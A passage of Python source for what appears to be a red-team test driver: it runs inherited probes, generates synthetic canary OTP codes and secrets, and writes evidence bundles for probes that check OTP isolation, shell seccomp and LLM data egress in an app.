    ap.add_argument("--cert-dir", required=True)
    ap.add_argument("--seed", default=str(int(time.time())))
    ap.add_argument("--knockout", default="")
    ap.add_argument("--only-probe", default="")
    ap.add_argument("--skip-v21-2", action="store_true", help="Skip re-running the 48 inherited V21.2 probes (e.g. focused V21.3 knockout)")
    args = ap.parse_args()

    run_dir = Path(args.run_dir)
    ev_root = run_dir / "evidence"
    ev_root.mkdir(parents=True, exist_ok=True)
    sink_file = Path(args.sink_log_dir) / "sink.jsonl"
    cert_dir = Path(args.cert_dir)

    only_new = args.only_probe in NEW_V21_3_PROBES
    if not args.skip_v21_2 and not only_new and args.knockout not in ("shell_seccomp", "otp_handoff_isolation"):
        v21_2_cmd = [
            sys.executable,
            str(V21_2_ORACLE / "d1_runner.py"),
            "--run-dir", str(run_dir),
            "--sink-log-dir", str(args.sink_log_dir),
            "--cert-dir", str(cert_dir),
            "--seed", args.seed,
        ]
        if args.knockout:
            v21_2_cmd.extend(["--knockout", args.knockout])
        if args.only_probe:
            v21_2_cmd.extend(["--only-probe", args.only_probe])
        rc_prev = subprocess.call(v21_2_cmd)
        if rc_prev != 0:
            print(f"D1_V21_3_DRIVER: inherited V21.2 d1_runner exited {rc_prev}", file=sys.stderr)
            return rc_prev
        _scan_pty_helper_binaries(ev_root / "RT-28")

    cdp = CdpClient()
    cdp_ok = cdp.connect()
    print(f"D1_V21_3_DRIVER: cdp_connected={cdp_ok} knockout={args.knockout or 'none'} only={args.only_probe or 'all'}", flush=True)

    # Generate OTP canaries for RT-31a..e (and RT-13t) deterministically since V21.2 canary.py leaves otp_code blank outside RT-29h
    c_map = {}
    for pid in NEW_V21_3_PROBES:
        c = generate_canaries(pid, args.seed)
        if not c.otp_code:
            c.otp_code = f"{int(hashlib.sha256(f'{pid}:{args.seed}:otp'.encode()).hexdigest()[:8], 16) % 900000 + 100000}"
        c_map[pid] = c
    extra_env = {
        "V21_3_RT31A_OTP": c_map["RT-31a"].otp_code,
        "V21_3_RT31B_OTP": c_map["RT-31b"].otp_code,
        "V21_3_RT31E_OTP": c_map["RT-31e"].otp_code,
        "V21_3_RT13U_SECRET": c_map["RT-13u"].api_secret,
    }
    rust_v21_3 = _run_rust_suite(
        "v21_3_d1_scripted_tests",
        "V21_3_RUST_OBS_OUT",
        ev_root / "_rust_v21_3_obs.json",
        ev_root,
        cert_dir,
        args.seed,
        knockout_guard=args.knockout,
        extra_env=extra_env,
    )
    print(f"D1_V21_3_DRIVER: rust_v21_3={len(rust_v21_3)}", flush=True)

    def emit(pid: str, obs: Dict[str, Any], audits: Optional[List[str]] = None, egress: Optional[List[str]] = None,
             sink_s: str = "", log_s: str = "") -> None:
        if args.only_probe and args.only_probe != pid:
            return
        r = rust_v21_3.get(pid, {})
        merged = dict(r.get("observations", {}))
        merged.update(obs)
        merged_audits = list(r.get("auditEvents", [])) + (audits or [])
        merged_egress = list(r.get("llmEgress", [])) + (egress or [])
        _write_probe_bundle(
            ev_root, pid, c_map[pid], merged, merged_audits,
            llm_egress_lines=merged_egress, sink_snapshot=sink_s, logcat_text=log_s,
        )

    # RT-13t
    if (not args.only_probe or args.only_probe == "RT-13t") and args.knockout != "otp_handoff_isolation":
        obs_13t, sink_13t = _test_live_rt13t(cdp, c_map["RT-13t"], sink_file, args.knockout)
        emit("RT-13t", obs_13t, sink_s=sink_13t)

    # RT-13u
    if (not args.only_probe or args.only_probe == "RT-13u") and args.knockout not in ("shell_seccomp", "otp_handoff_isolation"):
        obs_13u = _test_live_rt13u()
        # Check RT-10 and RT-12 evidence from V21.2 run if present
        rt10_pe = ev_root / "RT-10" / "probe_events.json"
        rt12_pe = ev_root / "RT-12" / "probe_events.json"
        if rt10_pe.exists() and rt12_pe.exists():
            obs_13u["rt10AndRt12EvidencePresent"] = True
        emit("RT-13u", obs_13u)

    # RT-31a..e
    if args.knockout != "shell_seccomp":
        ui_obs = _test_live_rt31e_ui(cdp)
        for pid in ("RT-31a", "RT-31b", "RT-31c", "RT-31d", "RT-31e"):
            extra = dict(ui_obs) if pid == "RT-31e" else {}
            if pid == "RT-31a":
                extra["modalHidesSaveToVault"] = ui_obs["modalHidesSaveToVault"]
                extra["kotlinOtpFillNeverSubmits"] = ui_obs["kotlinOtpFillNeverSubmits"]
            if pid == "RT-31b":
                extra["chatViewInterceptsOtp"] = ui_obs["chatViewInterceptsOtp"]
            emit(pid, extra)

    print(f"D1_V21_3_DRIVER_DONE evidence={ev_root}", flush=True)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
